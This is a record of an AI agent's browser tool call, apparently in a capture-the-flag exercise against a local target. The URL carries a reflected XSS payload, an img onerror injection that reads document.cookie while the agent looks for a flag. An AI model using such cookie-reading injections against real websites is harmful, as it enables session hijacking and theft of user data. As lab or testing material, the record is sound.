# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, read document.cookie and page body to find flag","directly_call_identifier":"read_cookies_via_xss","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:32826/page?name=%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3Ddocument.cookie%3E"}}
```

